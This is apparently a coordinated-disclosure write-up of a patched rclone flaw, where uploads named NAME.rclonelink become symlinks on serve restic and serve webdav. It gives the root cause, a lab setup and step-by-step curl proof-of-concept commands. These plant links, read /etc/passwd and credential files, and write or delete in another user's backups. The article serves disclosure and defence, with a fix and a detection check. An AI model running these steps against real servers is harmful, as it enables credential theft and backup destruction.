---
slug: rclone-serve-links-symlink-read
title: Reading outside the served root through planted symlinks in rclone serve
description: "With --links, rclone serve restic and serve webdav up to 1.76.0 let a logged-in client plant a symlink, read host files and cross --private-repos."
og:
  title: Reading outside the served root through planted symlinks in rclone serve
  description: How an upload named NAME.rclonelink became a real symlink on rclone's serve restic and serve webdav, and what it gave a logged-in client. Fixed in rclone 1.76.1, advisory GHSA-5wv3-crj9-jw4r (CVSS 4.0 7.6, high).
coauthors:
  - simon
  - mattias
  - jesse
  - patrik
  - magdalena
createdAt: 2026-12-10
updatedAt: 2026-12-10
publish: 2026-12-10
draft: false
tags:
  - Vulnerability Research
  - rclone
  - Symlink
  - Path Traversal
  - Broken Access Control
  - Go
  - Coordinated Disclosure
research:
  id: GHSA-5wv3-crj9-jw4r
  kind: advisory
  product: rclone up to 1.76.0
  cvss: 7.6
  cvssVector: CVSS:4.0/AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N
  status: patched
  disclosed: 2026-12-09
  advisory: https://github.com/rclone/rclone/security/advisories/GHSA-5wv3-crj9-jw4r
  # The article opens with its own facts table (score, CWEs, fixed version).
  card: false
related:
  - title: "Security research"
    href: "/notes/research"
    description: "Other disclosed findings, with severity and fix status."
  - title: "Path traversal"
    href: "/notes/web/path-traversal"
    description: "The same goal by other routes: getting a server to open a file outside the folder it meant to serve."
  - title: "Account takeover in wallabag"
    href: "/notes/research/wallabag-tagging-rule-import-account-takeover"
    description: "Another case of one input path skipping a check that the main path enforces."
  - title: "API security"
    href: "/notes/web/api-security"
    description: "For the cross-user half: testing whether a server checks what each user may reach."
---

# Reading outside the served root through planted symlinks in rclone serve

By Drake Axelrod, Simon Nilsson, Mattias Döj, Jesse Watson, Patrik Jezierski and Magdalena Glinkowska.

## What we found

[rclone](https://github.com/rclone/rclone) syncs files between storage systems, and it can also serve a directory over several protocols. `rclone serve restic` is a backend for [restic](https://restic.net/) backups, and `rclone serve webdav` is a WebDAV server.

The local back end has a flag, `--links` (or `--local-links`), that makes rclone store symlinks faithfully: a symlink called `NAME` is represented as an object called `NAME.rclonelink` whose content is the link target. That works in both directions. When a server runs with the flag, a client that uploads a file called `NAME.rclonelink` causes rclone to create a real symlink `NAME` on the server's disk, pointing wherever the upload's body says.

Writes through such a link were already contained. Reads were not. A logged-in client could plant a link and then read through it, which gave two results:

1. On `serve restic --private-repos`, one user reads, writes and deletes files in another user's repository.
2. On `serve restic` and `serve webdav`, a logged-in client reads files outside the served directory, such as `/etc/passwd` and the server's own htpasswd file.

The maintainers fixed it in rclone 1.76.1 and published [GHSA-5wv3-crj9-jw4r](https://github.com/rclone/rclone/security/advisories/GHSA-5wv3-crj9-jw4r).

| | |
| --- | --- |
| Product | rclone |
| Affected | 1.76.0 and earlier (we tested 1.76.0) |
| Fixed | 1.76.1 |
| Advisory | [GHSA-5wv3-crj9-jw4r](https://github.com/rclone/rclone/security/advisories/GHSA-5wv3-crj9-jw4r) |
| Score | CVSS 4.0 7.6, high, `AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` |
| CVE | none assigned when this was written |
| CWE | CWE-59 (link following), CWE-22 (path traversal), CWE-639 (authorization bypass through a user-controlled key) |
| Needs | a server running with `--links` or `--local-links`, and a login that can upload |

> **Note:** If you run `rclone serve restic` or `rclone serve webdav` with `--links` or `--local-links`, upgrade to 1.76.1 or later. Until you can, the advisory's workaround is to not use those flags with clients you would not trust with the whole of the host's filesystem. Then look for symlinks in the served directory that you did not create.

## How rclone stores symlinks

Without `--links`, the local back end ignores symlinks or follows them, depending on other flags. With `--links`, it translates them. Reading a directory that holds a symlink `photos` pointing at `/mnt/photos` lists an object named `photos.rclonelink` with the content `/mnt/photos`. Writing an object named `photos.rclonelink` does the reverse and creates the symlink.

That is what makes a backup of a directory tree with symlinks restorable. It also means that on a server, the name of an upload decides whether rclone writes a file or creates a link, and the client chooses the name.

## Root cause

On upload, `Fs.symlink` in `backend/local/local.go` creates the link with whatever target it was given:

```go
// symlink creates a symlink with the given target at localPath, removing
// any existing file or symlink there first. It goes through os.Root, which
// creates the link verbatim (the target may point anywhere, preserving a
// faithful backup) but refuses to create it through a planted symlink, and
// won't remove a directory in the way.
func (f *Fs) symlink(target, localPath string) (err error) {
	root, rel, err := f.osRoot(localPath)
	...
	if err := root.Remove(rel); err != nil && !os.IsNotExist(err) {
		return err
	}
	return root.Symlink(target, rel)
}
```

Creating a link with an arbitrary target is intended. The protection is meant to come afterwards: writes go through Go's `os.Root`, added as the fix for CVE-2026-54572, so a write that would pass through a link leaving the root fails.

Reads did not get the same treatment. `Object.Open` opened the joined path directly:

```go
	fd, err := file.Open(o.path)
```

Directory listings did the same (`os.Stat` then `os.Open` on the directory path), and the object lookup used `os.Lstat`, which follows symlinks in parent directories. A request for `NAME/file` was therefore served from wherever `NAME` pointed.

The restic server adds its own path check. `WithRemote` in `cmd/serve/restic/restic.go` validates the URL path with `iofs.ValidPath`:

```go
		if urlpath != "" && (urlpath == "." || !iofs.ValidPath(urlpath)) {
			http.Error(w, http.StatusText(http.StatusBadRequest), http.StatusBadRequest)
			return
		}
```

That rejects `.` and `..` elements, which closed an earlier traversal ([GHSA-fqj9-69pf-6pjg](https://github.com/advisories/GHSA-fqj9-69pf-6pjg)). It accepts a name ending in `.rclonelink`, because nothing is wrong with that name as a path.

## Crossing users on serve restic

`--private-repos` limits each user to repositories under `/<username>/`. The check, `checkPrivate`, compares the first segment of the URL path with the logged-in user.

A link at `/alice/x` whose target is `../bob` passes both checks: the path starts with `alice`, and it has no `..` element, since the `..` is in the upload's body. And because `../bob` stays inside the served root, `os.Root` has no objection either, so writes and deletes go through as well as reads.

The lab is two users on one server, with a marker in bob's repository:

```bash
printf 'alice:%s\nbob:%s\n' "$(openssl passwd -apr1 alicepw)" "$(openssl passwd -apr1 bobpw)" > htpasswd
rclone serve restic --addr :8094 --links --private-repos --htpasswd htpasswd /srv/restic
curl -u bob:bobpw -X POST 'http://127.0.0.1:8094/bob/?create=true'
curl -u bob:bobpw -X POST --data-binary 'bob-repository-config-canary-5512' http://127.0.0.1:8094/bob/config
```

Everything after that uses only alice's login.

<!-- steps -->

### Confirm the control holds

Asked directly, the server refuses:

```
$ curl -s -w '\n[HTTP %{http_code}]\n' -u alice:alicepw http://127.0.0.1:8094/bob/config
Forbidden

[HTTP 403]
```

### Plant the link

alice uploads a file into her own path. The name ends in `.rclonelink` and the body is the target:

```
$ curl -s -w '\n[HTTP %{http_code}]\n' -u alice:alicepw -X POST --data-binary '../bob' \
    http://127.0.0.1:8094/alice/poc637550.rclonelink

[HTTP 200]
```

On disk, `/srv/restic/alice/poc637550` is now a symlink to `../bob`.

### Read bob's repository

```
$ curl -s -w '\n[HTTP %{http_code}]\n' -u alice:alicepw http://127.0.0.1:8094/alice/poc637550/config
bob-repository-config-canary-5512
[HTTP 200]
```

### Write and delete in it

```
$ curl -s -w '\n[HTTP %{http_code}]\n' -u alice:alicepw -X POST --data-binary 'written-by-alice' \
    http://127.0.0.1:8094/alice/poc637550/keys/poc637550

[HTTP 200]

$ curl -s -w '\n[HTTP %{http_code}]\n' -u alice:alicepw -X DELETE \
    http://127.0.0.1:8094/alice/poc637550/keys/poc637550

[HTTP 200]
```

A user who can delete files in another user's restic repository can destroy that user's backups.

<!-- /steps -->

## Reading outside the served root

The same link with an absolute target leaves the served directory. On the restic server:

```
$ curl -s -w '\n[HTTP %{http_code}]\n' -u alice:alicepw -X POST --data-binary '/' \
    http://127.0.0.1:8094/alice/poc637550root.rclonelink

[HTTP 200]

$ curl -s -u alice:alicepw http://127.0.0.1:8094/alice/poc637550root/etc/passwd | head -n 1
root:x:0:0:root:/root:/bin/sh
```

Through that link we also downloaded the server's htpasswd file with both users' password hashes, `/etc/shadow` (the lab container runs rclone as root), and a canary `rclone.conf` placed at the image's default config path. On a real server that file holds the credentials for every configured remote. We did not read a real one.

### The extra step on WebDAV

`serve webdav` sits on rclone's VFS layer, which keeps its own view of the directory tree. A plain `PUT /x.rclonelink` does create the symlink, but the VFS then shows `x` as a link file, and `GET /x/passwd` returns 404.

Creating the directory first changes that. After `MKCOL /x`, the VFS holds `x` as a directory. `PUT /x.rclonelink` then replaces the empty directory on disk with the symlink: `root.Remove` succeeds on an empty directory, although the comment on `Fs.symlink` says it will not remove one. The VFS still believes `x` is a directory, so `GET /x/file` is passed to the back end and served through the link.

```bash
rclone serve webdav --addr :8095 --links --user alice --pass alicepw /srv/webdav
```

```
$ curl -s -w '\n[HTTP %{http_code}]\n' -u alice:alicepw -X MKCOL http://127.0.0.1:8095/poc637562
Created
[HTTP 201]

$ curl -s -w '\n[HTTP %{http_code}]\n' -u alice:alicepw -X PUT --data-binary '/etc' \
    http://127.0.0.1:8095/poc637562.rclonelink
Created
[HTTP 201]

$ curl -s -u alice:alicepw http://127.0.0.1:8095/poc637562/passwd | head -n 1
root:x:0:0:root:/root:/bin/sh
```

The read lasts for as long as the server keeps its cached view of that directory. After a restart the planted path returns 404, and a new `MKCOL` and `PUT` under a fresh name works again.

`--local-links` gives the same result as `--links` on both servers, and it is the flag the `serve webdav` documentation recommends. Other servers built on the VFS probably behaved like `serve webdav`. We tested only these two.

## Preconditions and limits

- The server has to run with `--links` or `--local-links`. Both are off by default. Without either flag the `.rclonelink` name is stored as an ordinary file and the reads return 404.
- The attacker needs a login that can upload. A request without credentials gets 401.
- Writes outside the served root fail. A write through a link to `/` aimed at `/tmp` returned 500 on restic and 405 on WebDAV, and `/tmp` stayed empty. The `os.Root` protection does what it says.
- The cross-user write and delete on `serve restic` work because the link target stays inside the root. They need `--private-repos` to matter: without it, users are not separated in the first place.
- What can be read depends on who rclone runs as. As root, that is everything. As a dedicated user, it is that user's files, which still include the htpasswd file and `rclone.conf`.
- We tested 1.76.0 only, from the official `rclone/rclone:1.76.0` image. The advisory lists every release up to 1.76.0 as affected.

The score reflects the `--private-repos` case, where both confidentiality and integrity are lost. For the outside-root read alone, on a single-user server, integrity is not affected, and we rated that 6.5 (medium) on CVSS 3.1 in the report. The 4.0 vector marks attack requirements as present because the server must be started with the flag.

rclone's documentation for the local back end says a symlink target "can point anywhere", and promises that rclone will not write through such a link. It said nothing about reads, or about clients of a server creating links. The `--private-repos` part does not depend on that text at all: the restic help says the flag limits users to repositories under their own name.

## The fix

rclone 1.76.1 changes both layers, as the advisory describes:

- The local back end no longer follows links that leave the root for lookups, reads, listings or the source of a move. Reads now have the containment that writes already had.
- `serve restic` refuses uploads whose name ends in `.rclonelink`. The restic repository layout has no use for such names, and this is what closes the cross-user case, because a link to `../bob` stays inside the root and would pass a containment check.

The first change alters behaviour for legitimate use, and the advisory says so: with `--links`, a file reached through an absolute symlink, or through one that climbs out of the root, can no longer be read or listed through the link. The symlinks themselves are still copied as `.rclonelink` objects, so backups that contain them are unaffected.

That matches the two fixes suggested in the report: reject the name at the restic layer, and open objects and directories for reading through `os.Root`.

We ran both scripts again on the official `rclone/rclone:1.76.1` image. On `serve restic` the link upload is refused with 400 and the reads return 404. On `serve webdav` the upload is still accepted, and the read through it returns 404.

## Checking an existing server

If you ran either server with one of the link flags and with users you do not fully trust, look for links you did not put there:

```bash
find /srv/restic -type l -exec ls -l {} +
```

In a restic repository there should be none. In a WebDAV share, anything pointing at an absolute path or containing `..` deserves a second look. If you find one, treat what it pointed at as read: rotate the passwords in the htpasswd file and any credentials in an `rclone.conf` the rclone process could reach, and check the other repositories for files that should not be there or are missing.

## Timeline

| Date | Event |
| --- | --- |
| 2026-11-30 | Reported to the maintainers through a GitHub private vulnerability report |
| 2026-12-01 | Report accepted, advisory moved from triage to draft |
| 2026-12-09 | [GHSA-5wv3-crj9-jw4r](https://github.com/rclone/rclone/security/advisories/GHSA-5wv3-crj9-jw4r) published, with 1.76.1 as the patched version |
| 2026-12-10 | This write-up published |

The maintainers accepted the report within a day and shipped a fix nine days after it was sent. The advisory credits the six of us, with Simon Nilsson as reporter and the rest as finders, and ncw, the maintainer, as the remediation developer.

## References

- [GHSA-5wv3-crj9-jw4r](https://github.com/rclone/rclone/security/advisories/GHSA-5wv3-crj9-jw4r): vendor advisory, with the full report, both scripts and the patch notes
- [Report, scripts and lab](https://github.com/drakeaxelrod/security-research/tree/main/rclone/GHSA-5wv3-crj9-jw4r-serve-links-symlink-read): a compose file that starts both servers on 1.76.0 and on 1.76.1, and the output of each run
- [GHSA-cf44-9pgv-m4xc](https://github.com/advisories/GHSA-cf44-9pgv-m4xc): CVE-2026-54572, the earlier fix that put writes behind `os.Root`
- [GHSA-fqj9-69pf-6pjg](https://github.com/advisories/GHSA-fqj9-69pf-6pjg): the earlier `--private-repos` bypass through `..` in the URL path
- [rclone local back end documentation](https://rclone.org/local/), for `--links` and `--local-links`
- [rclone serve restic](https://rclone.org/commands/rclone_serve_restic/) and [rclone serve webdav](https://rclone.org/commands/rclone_serve_webdav/)
- [Go `os.Root`](https://pkg.go.dev/os#Root), the containment primitive the fix extends to reads
- [advisory.md](advisory.md): the report as sent to the maintainers <!-- public-only -->
- [repro/](repro): the lab and scripts <!-- public-only -->
